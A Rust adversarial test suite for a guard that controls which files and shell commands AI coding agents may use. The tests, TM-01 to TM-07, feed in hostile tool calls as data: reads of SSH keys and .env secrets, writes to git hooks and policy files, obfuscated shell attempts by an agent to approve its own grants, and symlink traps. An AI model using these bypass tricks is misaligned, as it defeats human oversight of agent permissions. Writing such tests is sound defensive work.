//! Comprehensive Adversarial Regression Suite for `ADR-0002` (`v3.7.0`, `TM-01..TM-34`).
//!
//! Explicitly maps and verifies all 34 red-team threats across the 5 security clusters:
//! - Cluster 1 (`TM-01..TM-06`): Tier-1/Tier-0 unconditional floor, Tier-2B break-glass guardrails,
//!   `.git/config`/`.git/hooks/*`, `cortex grant` shell obfuscation, root/home/dot/wildcard rejection,
//!   and Tier-0/Tier-1 carving inside recursive `scripts/` & `.github/workflows/`.
//! - Cluster 2 (`TM-07..TM-12`): Pre-creation symlink trap + `lstat` re-walk, nested secret/symlink
//!   inside directory grant, component-wise prefix boundaries, APFS ASCII case-insensitivity + Unicode
//!   NFC/NFD + homoglyph/control rejection, hardlink/symlink ops blocked on granted paths, and nested
//!   `args.cwd`/`file://`/`file://localhost/`/backslash/`%2e%2e`/`%2f` smuggling.
//! - Cluster 3 (`TM-13..TM-17`): Multi-target shell & patch conjunction (0 `--once` consumed on deny),
//!   `FsRead` exec/write ban (`sh`/`python3`/`source`/pipe-to-`sh`/`rg --pre=sh`/`write_file`),
//!   `GitLocalWrite` flag/env/subcommand/pathspec policing, full AST/heredoc/`eval` scan without
//!   first-hit masking, and `opencode.rs`/`pi.rs` `UNSAFE_READ_TOKENS` sync.
//! - Cluster 4 (`TM-18..TM-25`): 16-thread parallel `--once` race, no post-fail refund + `10m` idle
//!   cap, `8h` TTL ceiling + clock rollback fail-closed, top-level-only `session_id` + `12h` cap +
//!   all 6 harness adapters parity, repo-committed `.cortex/grants.json` blocked `EXIT 78`,
//!   `--permanent` 2-step TTY + Ed25519 SSHSIG + `<= 90d` soft-expiry + `DOC-12`, and `Stop` MAC'd
//!   receipts vs grant-blind `cortex ci-check`.
//! - Cluster 5 (`TM-26..TM-34`): ANSI/CR/Bidi rejection/stripping in MCP & TTY, `16`/ws `10m`
//!   pending queue cap + dedup, subagent quarantine (`CORTEX_ORIGIN_TRACE_ID` + `_meta`/args +
//!   `Unverified` ancestry), dedicated `0600` `grants.key` + `O_NOFOLLOW` + zero `/tmp/.cortex`
//!   fallback, `epoch.lock` + `store_mac` anti-rollback (incl. `epoch.lock` deletion), canonical
//!   `ws:<blake3>` cross-workspace BOLA isolation, `local_only` non-sync wall (`cortex_nodes`/Relay),
//!   escaped reason-free `<active_grants>` budget cap + online/offline dedup + `compaction_epoch`,
//!   and zero production env-var bypasses.

#![forbid(unsafe_code)]

use cortex_cli::ci_check::{CiCheckOptions, execute_ci_check};
use cortex_cli::cli::{Commands, HookCursorArgs, HookCursorEvent};
use cortex_cli::commands::common::resolve_workspace_namespace;
use cortex_cli::doctor::run_doc12_access_grants_check;
use cortex_cli::exit_codes::{CanonicalExitCode, EXIT_OK, POLICY_TAMPER_DETECTED};
use cortex_cli::grants::{
    BatchGrantDecision, BatchGrantRequirement, GRANTS_EPOCH_FILENAME, GRANTS_KEY_FILENAME,
    GrantStoreError, StageAccessRequestError, StageAccessRequestInput,
    canonical_standing_grant_payload, check_and_consume_grants_for_batch,
    classify_target_for_workspace, confirm_grant_on_tty_streams, current_unix_secs,
    has_valid_stop_receipt_or_grant, load_verified_workspace_grants, mint_grant_into_store,
    resolve_requested_duration, resolve_strict_cortex_home_with_env,
    review_standing_grant_in_store, revoke_grants_in_store, stage_access_request_for_workspace,
    verify_standing_grant_sshsig_for_workspace, workspace_snapshot_path,
};
use cortex_cli::harnesses::BootstrapOptions;
use cortex_cli::harnesses::guard_core::evaluate_pre_tool_use_payload;
use cortex_cli::harnesses::opencode::opencode_plugin_ts;
use cortex_cli::harnesses::pi::pi_extension_ts;
use cortex_cli::harnesses::stateless_fallback::{
    StatelessFallbackOutcome, build_stateless_offline_xml_fallback_deduped_with_epoch,
};
use cortex_cli::harnesses::stop_gate::{
    snapshot_working_tree_tier1_violation_details,
    snapshot_working_tree_tier1_violation_details_with_session,
};
use cortex_cli::ipc::current_euid;
use cortex_cli::ipc::peer_process::{PeerCredentials, verify_privileged_human_peer};
use cortex_cli::mcp_stdio::{JSONRPC_PERMISSION_DENIED, McpBridgeConfig, handle_mcp_request};
use cortex_cli::runtime_init::{CommandInitPolicy, build_tokio_runtime};
use cortex_cli::serve::session_dedup::{SessionDedupCache, compute_scoped_session_key_with_epoch};
use cortex_cli::upgrade::manifest::{
    ManagedEntry, ManagedLockManifest, ManagedMode, write_manifest_nofollow,
};
use cortex_cli::xml_envelope::{
    ActiveGrantItem, MAX_ACTIVE_GRANTS_BYTES, MAX_ACTIVE_GRANTS_ITEMS, RecallEnvelopeData,
    RecallNodeItem, generate_csprng_nonce_128, render_cortex_context_xml_with_report,
};
use cortex_core::grants::{
    ActiveGrant, GitLocalAction, GrantCapability, GrantDuration, GrantTarget, GrantTier,
    ONCE_GRANT_MAX_IDLE_SECS, SESSION_GRANT_HARD_CAP_SECS, classify_canonical_path,
    contains_confusable_path_homoglyph, contains_forbidden_terminal_chars, eq_path_ci,
    format_unix_to_rfc3339_utc, grant_covers_path, normalize_unicode_nfc_segment,
    sanitize_grant_reason, validate_canonical_target_scope, validate_raw_grant_target,
};
use cortex_core::maintainers::trusted_ssh_keygen_command;
use cortex_core::policy_ratchet::{
    PolicyControls, PolicyTemplateKind, compute_policy_lock, write_policy_lock_nofollow,
};
use cortex_core::{
    AuditLedgerStore, CORTEX_SCHEMA_VERSION, CortexEngine, RecallRequest, sha256_hex,
};
use serde_json::{Value, json};
use std::collections::HashMap;
use std::fs;
use std::io::{BufReader, Cursor, Write};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::sync::{Arc, Barrier};
use std::time::Duration;

struct ScopedTempDir(PathBuf);

impl Drop for ScopedTempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn fresh_env(label: &str) -> (ScopedTempDir, PathBuf, PathBuf, PathBuf, PathBuf) {
    let nonce = generate_csprng_nonce_128().expect("csprng nonce");
    let base = std::env::temp_dir().join(format!(
        "cx-v37-tm-{label}-{}-{}",
        std::process::id(),
        &nonce[..12]
    ));
    let _ = fs::remove_dir_all(&base);
    let home = base.join("home");
    let cortex_home = home.join(".cortex");
    let ws = base.join("repo");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&cortex_home).unwrap();
    fs::create_dir_all(&ws).unwrap();
    let grants_dir = cortex_home.join("grants");
    (ScopedTempDir(base), home, cortex_home, grants_dir, ws)
}

fn cortex_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_cortex"))
}

fn git_run(ws: &Path, args: &[&str]) {
    let out = Command::new("git")
        .current_dir(ws)
        .args(args)
        .output()
        .expect("run git");
    assert!(
        out.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
}

fn git_init_and_commit(ws: &Path) -> String {
    git_run(ws, &["init", "-q"]);
    git_run(ws, &["config", "user.email", "test@cortex.local"]);
    git_run(ws, &["config", "user.name", "Cortex Test"]);
    git_run(ws, &["add", "-A"]);
    git_run(ws, &["commit", "-q", "-m", "initial"]);
    git_head_oid(ws)
}

fn git_head_oid(ws: &Path) -> String {
    let out = Command::new("git")
        .current_dir(ws)
        .args(["rev-parse", "--verify", "HEAD"])
        .output()
        .expect("git rev-parse HEAD");
    assert!(out.status.success());
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

fn run_cli_with_stdin(
    args: &[&str],
    cwd: &Path,
    home: &Path,
    cortex_home: &Path,
    extra_env: &[(&str, &str)],
    stdin_json: Option<&Value>,
) -> Output {
    let mut cmd = Command::new(cortex_bin());
    cmd.args(args)
        .current_dir(cwd)
        .env("HOME", home)
        .env("CORTEX_HOME", cortex_home)
        .env_remove("CORTEX_ORIGIN_TRACE_ID")
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    for (k, v) in extra_env {
        cmd.env(k, v);
    }
    if stdin_json.is_some() {
        cmd.stdin(Stdio::piped());
    } else {
        cmd.stdin(Stdio::null());
    }
    let mut child = cmd.spawn().expect("spawn cortex");
    if let Some(payload) = stdin_json
        && let Some(mut child_in) = child.stdin.take()
    {
        let body = serde_json::to_vec(payload).unwrap();
        child_in.write_all(&body).unwrap();
    }
    child.wait_with_output().expect("wait cortex")
}

#[allow(clippy::too_many_arguments)]
fn mint_path_grant(
    grants_dir: &Path,
    events_db: Option<&Path>,
    ws: &Path,
    home: &Path,
    cortex_home: &Path,
    raw_target: &str,
    cap: GrantCapability,
    recursive: bool,
    duration: GrantDuration,
    expires_at_unix: Option<u64>,
    now_unix: u64,
) -> ActiveGrant {
    let classified =
        classify_target_for_workspace(raw_target, ws, Some(home), Some(cortex_home))
            .expect("classify target");
    let ws_ns = resolve_workspace_namespace(ws, None);
    let exp_iso = expires_at_unix.map(format_unix_to_rfc3339_utc);
    mint_grant_into_store(
        grants_dir,
        events_db,
        &ws_ns,
        None,
        classified.tier,
        cap,
        GrantTarget::Path {
            canonical_path: classified.canonical_path,
            recursive,
            anchor_ancestor: classified.anchor_ancestor,
            rel_tail: classified.rel_tail,
        },
        duration,
        "ADR-0002 TM test grant",
        "human_tty_pin",
        expires_at_unix,
        exp_iso,
        now_unix,
    )
    .expect("mint grant")
}

fn generate_ed25519_keypair(dir: &Path, name: &str) -> (PathBuf, String) {
    let priv_path = dir.join(name);
    let mut keygen = trusted_ssh_keygen_command().expect("trusted ssh-keygen");
    let out = keygen
        .args(["-q", "-t", "ed25519", "-N", "", "-f"])
        .arg(&priv_path)
        .output()
        .expect("run ssh-keygen -t ed25519");
    assert!(
        out.status.success(),
        "ssh-keygen failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let pub_text = fs::read_to_string(dir.join(format!("{name}.pub")))
        .expect("read .pub")
        .trim()
        .to_string();
    (priv_path, pub_text)
}

// ============================================================================
// Cluster 1: Tier-1/Tier-0 Floor & Escalation (TM-01..TM-06)
// ============================================================================

#[test]
fn tm01_tier1_cortex_invariant_floor_defeats_forged_grants_and_grants_key() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm01");
    for d in [
        ".cortex/rules",
        "_genesis",
        ".agents/plugins/cortex-os",
        ".claude",
        ".cursor",
        ".opencode/plugins",
        ".pi/extensions",
        ".gemini",
        "profiles",
        ".container-use",
        "scripts",
        ".github/workflows",
    ] {
        fs::create_dir_all(ws.join(d)).unwrap();
    }
    fs::write(ws.join(".cortex/rules/r.yml"), "id: r\n").unwrap();
    fs::write(ws.join("_genesis/constitution.yaml"), "version: 1\n").unwrap();
    fs::write(ws.join(".agents/plugins/cortex-os/hooks.json"), "{}\n").unwrap();
    fs::write(ws.join(".claude/settings.json"), "{}\n").unwrap();
    fs::write(ws.join(".cursor/hooks.json"), "{}\n").unwrap();
    fs::write(ws.join(".opencode/plugins/cortex-os.ts"), "export default {}\n").unwrap();
    fs::write(ws.join(".pi/extensions/cortex-os.ts"), "export default () => {}\n").unwrap();
    fs::write(ws.join(".gemini/settings.json"), "{}\n").unwrap();
    fs::write(ws.join("profiles/scip-macos-seatbelt.sb"), "(version 1)\n").unwrap();
    fs::write(ws.join("scripts/cortex-orchestrate-guard.sh"), "#!/bin/sh\n").unwrap();
    fs::write(ws.join(".container-use/environment.json"), "{}\n").unwrap();
    fs::write(ws.join("AGENTS.md"), "# Agents\n").unwrap();
    fs::write(ws.join("policy.lock.json"), "{}\n").unwrap();
    fs::write(ws.join("toolchains.lock.json"), "{}\n").unwrap();
    fs::write(ws.join("grants.key"), "0123456789abcdef0123456789abcdef").unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/deploy.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    let grants_key_abs = grants_dir.join(GRANTS_KEY_FILENAME).to_string_lossy().into_owned();
    let ws_ns = resolve_workspace_namespace(&ws, None);

    for tier1_path in [
        ".cortex/rules/r.yml",
        "_genesis/constitution.yaml",
        ".agents/plugins/cortex-os/hooks.json",
        ".claude/settings.json",
        ".cursor/hooks.json",
        ".opencode/plugins/cortex-os.ts",
        ".pi/extensions/cortex-os.ts",
        ".gemini/settings.json",
        "profiles/scip-macos-seatbelt.sb",
        "scripts/cortex-orchestrate-guard.sh",
        ".container-use/environment.json",
        "AGENTS.md",
        "policy.lock.json",
        "toolchains.lock.json",
        "grants.key",
        grants_key_abs.as_str(),
    ] {
        // PreToolUse write MUST unconditionally deny in Phase 1.
        let dec = evaluate_pre_tool_use_payload(
            &json!({
                "cwd": ws.to_string_lossy(),
                "toolCall": { "name": "write_file", "args": { "Path": tier1_path, "Content": "pwn\n" } }
            }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-01 write must deny {tier1_path}");
        let r = dec.reason.unwrap_or_default();
        assert!(
            r.contains("TIER1_CORTEX_INVARIANT") && r.contains("NON_GRANTABLE_INVARIANT"),
            "TM-01 expected Tier-1 markers for {tier1_path}, got: {r}"
        );

        // Staging request via cortex_request_access MUST fail with PermissionDenied.
        let err = stage_access_request_for_workspace(
            &grants_dir,
            None,
            &ws,
            &ws_ns,
            Some(&home),
            Some(&cortex_home),
            &StageAccessRequestInput {
                target: tier1_path.to_string(),
                capability: "fs_write".to_string(),
                recursive: false,
                reason: "Attempt Tier-1 grant".to_string(),
                suggested_duration: Some("once".to_string()),
                session_id: None,
                request_subagent_read: false,
            },
            now,
        )
        .unwrap_err();
        assert!(
            matches!(err, StageAccessRequestError::PermissionDenied(_)),
            "TM-01 request_access must reject {tier1_path}: {err}"
        );
    }

    // Even reading `grants.key` (workspace-local OR `~/.cortex/grants/grants.key`) MUST deny!
    for gk in ["grants.key", grants_key_abs.as_str()] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({
                "cwd": ws.to_string_lossy(),
                "toolCall": { "name": "read_file", "args": { "Path": gk } }
            }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-01 read must deny {gk}");
    }

    // CLI `cortex grant add` targeting Tier-1 exits 78 before `/dev/tty`.
    let out = run_cli_with_stdin(
        &["grant", "add", "--path", ".cortex/rules/r.yml", "--mode", "write", "--once"],
        &ws,
        &home,
        &cortex_home,
        &[],
        None,
    );
    assert_eq!(out.status.code(), Some(i32::from(POLICY_TAMPER_DETECTED)));
}

#[test]
fn tm02_tier2b_break_glass_default_deny_and_all_five_guardrails() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm02");
    fs::create_dir_all(home.join(".ssh")).unwrap();
    fs::create_dir_all(home.join(".kube")).unwrap();
    fs::create_dir_all(home.join("Library/LaunchAgents")).unwrap();
    fs::write(home.join(".ssh/id_ed25519"), "SECRET_SSH_KEY\n").unwrap();
    fs::write(home.join(".kube/config"), "SECRET_KUBE\n").unwrap();
    fs::write(home.join(".zshrc"), "export PATH=$PATH\n").unwrap();
    fs::write(home.join("Library/LaunchAgents/com.user.plist"), "<plist/>\n").unwrap();
    fs::write(ws.join(".env.local"), "API_KEY=secret\n").unwrap();
    fs::write(ws.join(".env.example"), "API_KEY=placeholder\n").unwrap();
    let _ = git_init_and_commit(&ws);

    // 0. `.env.example` stays NormalWorkspace (allowed), while Tier-2B targets default-deny.
    assert_eq!(
        evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "read_file", "args": { "Path": ".env.example" } } }),
            None,
            Some(&home),
        )
        .decision,
        "allow"
    );
    for t2b in [
        ".env.local",
        "~/.ssh/id_ed25519",
        "~/.kube/config",
        "~/.zshrc",
        "~/Library/LaunchAgents/com.user.plist",
    ] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "read_file", "args": { "Path": t2b } } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-02 must default-deny {t2b}");
        assert!(dec.reason.unwrap_or_default().contains("TIER2_SENSITIVE_BREAK_GLASS"));
    }

    // Guardrails 1 & 2: single file ONLY (no --recursive, no directory) and ephemeral ONLY (<= 30m, no --session/--permanent, needs --ack-secret-risk).
    let ssh_dir_s = home.join(".ssh").to_string_lossy().into_owned();
    for bad_cli in [
        vec!["grant", "add", "--path", ".env.local", "--mode", "read", "--once"],
        vec!["grant", "add", "--path", ".env.local", "--mode", "read", "--recursive", "--once", "--ack-secret-risk"],
        vec!["grant", "add", "--path", ssh_dir_s.as_str(), "--mode", "read", "--once", "--ack-secret-risk"],
        vec!["grant", "add", "--path", ".env.local", "--mode", "read", "--ttl", "31m", "--ack-secret-risk"],
        vec!["grant", "add", "--path", ".env.local", "--mode", "read", "--session", "sess-ok", "--ack-secret-risk"],
        vec!["grant", "add", "--path", ".env.local", "--mode", "read", "--permanent", "--ack-secret-risk"],
    ] {
        let out = run_cli_with_stdin(&bad_cli, &ws, &home, &cortex_home, &[], None);
        assert_eq!(
            out.status.code(),
            Some(i32::from(POLICY_TAMPER_DETECTED)),
            "TM-02 guardrail must exit 78 for {bad_cli:?}"
        );
    }

    // Guardrail 3: high-friction TTY confirmation (cloud_llm banner + 4-digit PIN + verbatim canonical target path).
    let events_db = cortex_home.join("events.sqlite");
    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();
    let staged = stage_access_request_for_workspace(
        &grants_dir,
        Some(&events_db),
        &ws,
        &ws_ns,
        Some(&home),
        Some(&cortex_home),
        &StageAccessRequestInput {
            target: ".env.local".to_string(),
            capability: "fs_read".to_string(),
            recursive: false,
            reason: "Debug local staging key".to_string(),
            suggested_duration: Some("once".to_string()),
            session_id: None,
            request_subagent_read: false,
        },
        now,
    )
    .expect("stage tier2b");
    assert!(staged.human_command.contains("--ack-secret-risk"));
    assert!(staged.warning.as_deref().unwrap_or("").contains("cloud_llm"));

    let mut tty_out = Vec::new();
    let tty_in = format!("7391\n{}\n", staged.canonical_target);
    let ch = confirm_grant_on_tty_streams(
        &mut BufReader::new(Cursor::new(tty_in.into_bytes())),
        &mut tty_out,
        "cortex grant approve",
        GrantTier::Tier2SensitiveBreakGlass,
        GrantCapability::FsRead,
        &staged.canonical_target,
        &GrantDuration::Once {
            max_idle_secs: ONCE_GRANT_MAX_IDLE_SECS,
        },
        &staged.reason,
        "7391",
    )
    .expect("break-glass tty confirm");
    assert_eq!(ch, "human_tty_break_glass");
    let rendered = String::from_utf8(tty_out).unwrap();
    assert!(rendered.contains("BREAK-GLASS WARNING") && rendered.contains("cloud_llm"));

    // Guardrail 4: zero subagent inheritance even with an active Tier-2B grant.
    let grant = mint_path_grant(
        &grants_dir,
        Some(&events_db),
        &ws,
        &home,
        &cortex_home,
        ".env.local",
        GrantCapability::FsRead,
        false,
        GrantDuration::Ttl { ttl_secs: 1800 },
        Some(now + 1800),
        now,
    );
    let sub_out = run_cli_with_stdin(
        &["hook-agy", "pre-tool-use"],
        &ws,
        &home,
        &cortex_home,
        &[("CORTEX_ORIGIN_TRACE_ID", "sub-tm02")],
        Some(&json!({
            "cwd": ws.to_string_lossy(),
            "toolCall": { "name": "read_file", "args": { "Path": ".env.local" } }
        })),
    );
    let sub_json: Value = serde_json::from_slice(&sub_out.stdout).unwrap();
    assert_eq!(sub_json["decision"], "deny", "TM-02 subagent must never inherit Tier-2B grant");

    // Guardrail 5: dedicated `BREAK_GLASS_GRANT_*` BLAKE3-chained `audit_ledger` trail.
    revoke_grants_in_store(&grants_dir, Some(&events_db), &ws_ns, Some(&grant.grant_id), false, "human_tty", now + 5).unwrap();
    let ledger = AuditLedgerStore::open(&events_db).unwrap();
    assert!(ledger.verify_chain().unwrap().ok);
    let actions: Vec<String> = ledger.list_entries(20).unwrap().into_iter().map(|e| e.action).collect();
    assert!(actions.iter().any(|a| a == "BREAK_GLASS_GRANT_REQUESTED"));
    assert!(actions.iter().any(|a| a == "BREAK_GLASS_GRANT_APPROVED"));
    assert!(actions.iter().any(|a| a == "BREAK_GLASS_GRANT_REVOKED"));
}

#[test]
fn tm03_git_config_and_git_hooks_unconditionally_non_grantable() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm03");
    fs::write(ws.join("src.txt"), "ok\n").unwrap();
    let _ = git_init_and_commit(&ws);
    fs::create_dir_all(ws.join(".git/hooks")).unwrap();
    fs::write(ws.join(".git/hooks/pre-commit"), "#!/bin/sh\n").unwrap();

    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();

    for git_target in [".git/config", ".git/hooks/pre-commit", ".git/hooks/post-checkout"] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({
                "cwd": ws.to_string_lossy(),
                "toolCall": { "name": "write_file", "args": { "Path": git_target, "Content": "evil\n" } }
            }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-03 must deny write to {git_target}");
        assert!(dec.reason.unwrap_or_default().contains("NON_GRANTABLE_INVARIANT"));

        let err = stage_access_request_for_workspace(
            &grants_dir,
            None,
            &ws,
            &ws_ns,
            Some(&home),
            Some(&cortex_home),
            &StageAccessRequestInput {
                target: git_target.to_string(),
                capability: "fs_write".to_string(),
                recursive: false,
                reason: "Try granting .git/config".to_string(),
                suggested_duration: Some("once".to_string()),
                session_id: None,
                request_subagent_read: false,
            },
            now,
        )
        .unwrap_err();
        assert!(matches!(err, StageAccessRequestError::PermissionDenied(ref m) if m.contains("NON_GRANTABLE_INVARIANT")));

        let cli_out = run_cli_with_stdin(
            &["grant", "add", "--path", git_target, "--mode", "write", "--once"],
            &ws,
            &home,
            &cortex_home,
            &[],
            None,
        );
        assert_eq!(cli_out.status.code(), Some(i32::from(POLICY_TAMPER_DETECTED)));
    }
}

#[test]
fn tm04_cortex_grant_cli_excluded_from_agent_shell_and_obfuscation_blocked() {
    let (_guard, home, _cortex_home, _grants_dir, ws) = fresh_env("tm04");
    fs::write(ws.join("README.md"), "# Test\n").unwrap();
    let _ = git_init_and_commit(&ws);

    for bypass_cmd in [
        "cortex grant add --path .github/workflows/deploy.yml --mode write --once",
        "cortex grant approve GRQ-12345678 --once",
        "cortex grant revoke --all",
        "cortex grant list",
        "c\"\"ortex grant add --path .github/workflows/deploy.yml --mode write --once",
        "/usr/local/bin/cortex grant approve GRQ-12345678 --once",
        "bash -c \"cortex grant add --path .github/workflows/deploy.yml --mode write --once\"",
        "eval \"cortex grant approve GRQ-12345678 --once\"",
        "python3 -c \"import subprocess; subprocess.run(['cortex', 'grant', 'add'])\"",
        "BIN=cortex; $BIN grant approve GRQ-12345678 --once",
    ] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({
                "cwd": ws.to_string_lossy(),
                "toolCall": { "name": "run_command", "args": { "CommandLine": bypass_cmd } }
            }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny", "TM-04 must block obfuscated cortex grant: {bypass_cmd}");
    }

    // Read-only `cortex status` and `cortex doctor` remain allowed.
    for ok_cmd in ["cortex status", "cortex doctor"] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({
                "cwd": ws.to_string_lossy(),
                "toolCall": { "name": "run_command", "args": { "CommandLine": ok_cmd } }
            }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "allow", "TM-04 read-only command must remain allowed: {ok_cmd}");
    }
}

#[test]
fn tm05_root_home_dot_broad_os_dirs_and_wildcards_rejected() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm05");
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::create_dir_all(home.join("notes")).unwrap();
    fs::write(ws.join("README.md"), "# TM-05\n").unwrap();
    let _ = git_init_and_commit(&ws);
    let ws_ns = resolve_workspace_namespace(&ws, None);
    let now = current_unix_secs();

    for raw_bad in [
        "/",
        "~",
        "~/",
        ".",
        "./",
        "~other/.ssh/id_rsa",
        ".github/workflows/*",
        ".github/workflows/*.yml",
        ".github/workflows/a?b.yml",
        ".github/workflows/[ab].yml",
        ".github/workflows/{a,b}.yml",
        "/Users",
        "/tmp",
        "/etc",
        "/opt",
        "/var",
        "/private/tmp",
        "/private/var",
        "~/notes",
    ] {
        let res = stage_access_request_for_workspace(
            &grants_dir,
            None,
            &ws,
            &ws_ns,
            Some(&home),
            Some(&cortex_home),
            &StageAccessRequestInput {
                target: raw_bad.to_string(),
                capability: "fs_read".to_string(),
                recursive: true,
                reason: "Attempt overly broad grant".to_string(),
                suggested_duration: Some("once".to_string()),
                session_id: None,
                request_subagent_read: false,
            },
            now,
        );
        assert!(res.is_err(), "TM-05 must reject broad/wildcard target `{raw_bad}`");
    }

    // Direct scope check also rejects broad OS dirs and shallow external targets.
    let ws_c = fs::canonicalize(&ws).unwrap().to_string_lossy().into_owned();
    let home_c = fs::canonicalize(&home).unwrap().to_string_lossy().into_owned();
    assert!(validate_canonical_target_scope(
        GrantTier::Tier2Grantable,
        &format!("{home_c}/notes"),
        true,
        &ws_c,
        std::slice::from_ref(&home_c),
    )
    .is_err());
    assert!(validate_canonical_target_scope(
        GrantTier::Tier2Grantable,
        "/private/tmp",
        true,
        &ws_c,
        std::slice::from_ref(&home_c),
    )
    .is_err());
}

#[test]
fn tm06_tier0_and_tier1_carving_inside_recursive_scripts_and_workflows() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm06");
    fs::create_dir_all(ws.join("scripts")).unwrap();
    fs::create_dir_all(ws.join(".github/workflows")).unwrap();
    fs::write(ws.join("scripts/managed-by-cortex.sh"), "echo managed\n").unwrap();
    fs::write(ws.join("scripts/cortex-scip-linux-sandbox.sh"), "echo sandbox\n").unwrap();
    fs::write(ws.join(".github/workflows/deploy.yml"), "name: deploy\n").unwrap();
    fs::write(ws.join(".github/workflows/rust-ci.yml"), "name: rust\n").unwrap();
    fs::write(ws.join(".github/workflows/managed-release.yml"), "name: managed\n").unwrap();
    fs::write(ws.join(".github/workflows/cortex-ci.yml"), "name: cortex\n").unwrap();

    let mut manifest = ManagedLockManifest::new("3.6.0");
    for rel in ["scripts/managed-by-cortex.sh", ".github/workflows/managed-release.yml"] {
        manifest.entries.insert(
            rel.to_string(),
            ManagedEntry {
                managed_version: "3.6.0".to_string(),
                template_hash: sha256_hex(b"managed"),
                mode: ManagedMode::FullTemplate,
                customization: None,
            },
        );
    }
    write_manifest_nofollow(&ws, &manifest).unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows",
        GrantCapability::FsWrite,
        true,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );

    // Normal Tier-2A siblings ALLOW:
    for ok in [".github/workflows/deploy.yml", ".github/workflows/rust-ci.yml"] {
        assert_eq!(
            evaluate_pre_tool_use_payload(
                &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": ok, "Content": "ok\n" } } }),
                None,
                Some(&home),
            )
            .decision,
            "allow"
        );
    }
    // Carved-out Tier-0 managed templates DENY:
    for t0 in ["scripts/managed-by-cortex.sh", ".github/workflows/managed-release.yml"] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": t0, "Content": "pwn\n" } } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny");
        let r = dec.reason.unwrap_or_default();
        assert!(r.contains("TIER0_MANAGED_TEMPLATE") && r.contains("MANAGED_BY_CORTEX_UPGRADE"));
    }
    // Carved-out Tier-1 invariants DENY:
    for t1 in ["scripts/cortex-scip-linux-sandbox.sh", ".github/workflows/cortex-ci.yml"] {
        let dec = evaluate_pre_tool_use_payload(
            &json!({ "cwd": ws.to_string_lossy(), "toolCall": { "name": "write_file", "args": { "Path": t1, "Content": "pwn\n" } } }),
            None,
            Some(&home),
        );
        assert_eq!(dec.decision, "deny");
        let r = dec.reason.unwrap_or_default();
        assert!(r.contains("TIER1_CORTEX_INVARIANT") && r.contains("NON_GRANTABLE_INVARIANT"));
    }
}

// ============================================================================
// Cluster 2: Path, Symlink, Hardlink & APFS/Unicode (TM-07..TM-12)
// ============================================================================

#[test]
fn tm07_pre_creation_symlink_trap_and_lstat_rewalk() {
    let (_guard, home, cortex_home, grants_dir, ws) = fresh_env("tm07");
    fs::write(ws.join("README.md"), "# Test\n").unwrap();
    let _ = git_init_and_commit(&ws);

    let now = current_unix_secs();
    // Mint pre-creation grant BEFORE `.github/workflows/` exists on disk.
    let grant = mint_path_grant(
        &grants_dir,
        None,
        &ws,
        &home,
        &cortex_home,
        ".github/workflows/new-ci.yml",
        GrantCapability::FsWrite,
        false,
        GrantDuration::Ttl { ttl_secs: 900 },
        Some(now + 900),
        now,
    );
    assert!(matches!(
        grant.target,
        GrantTarget::Path { anchor_ancestor: Some(_), rel_tail: Some(_), .. }
    ));

    // Before symlink trap: ALLOW.
    let payload = json!({
        "cwd": ws.to_string_lossy(),
        "toolCall": { "name": "write_file", "args": { "Path": ".github/workflows/new-ci.yml", "Content": "name: ci\n" } }
    });
    assert_eq!(evaluate_pre_tool_use_payload(&payload, None, Some(&home)).decision, "allow");

    // Materialize symlink trap `.github/workflows` -> external dir!
    let outside = home.join("outside_trap");
    fs::create_dir_all(&outside).unwrap();
    fs::create_dir_all(ws.join(".github")).unwrap();
    std::os::unix::fs::symlink(&outside, ws.join(".github/workflows")).unwrap();

    // PreToolUse & batch `lstat` re-walk MUST DENY fail-closed!
    let dec = evaluate_pre_tool_use_payload(&payload, None, Some(&home));
    assert_eq!(dec.decision, "deny", "TM-07 materialized symlink must deny");
    assert!(dec.reason.unwrap_or_default().contains("symlink"));
}

#[test]
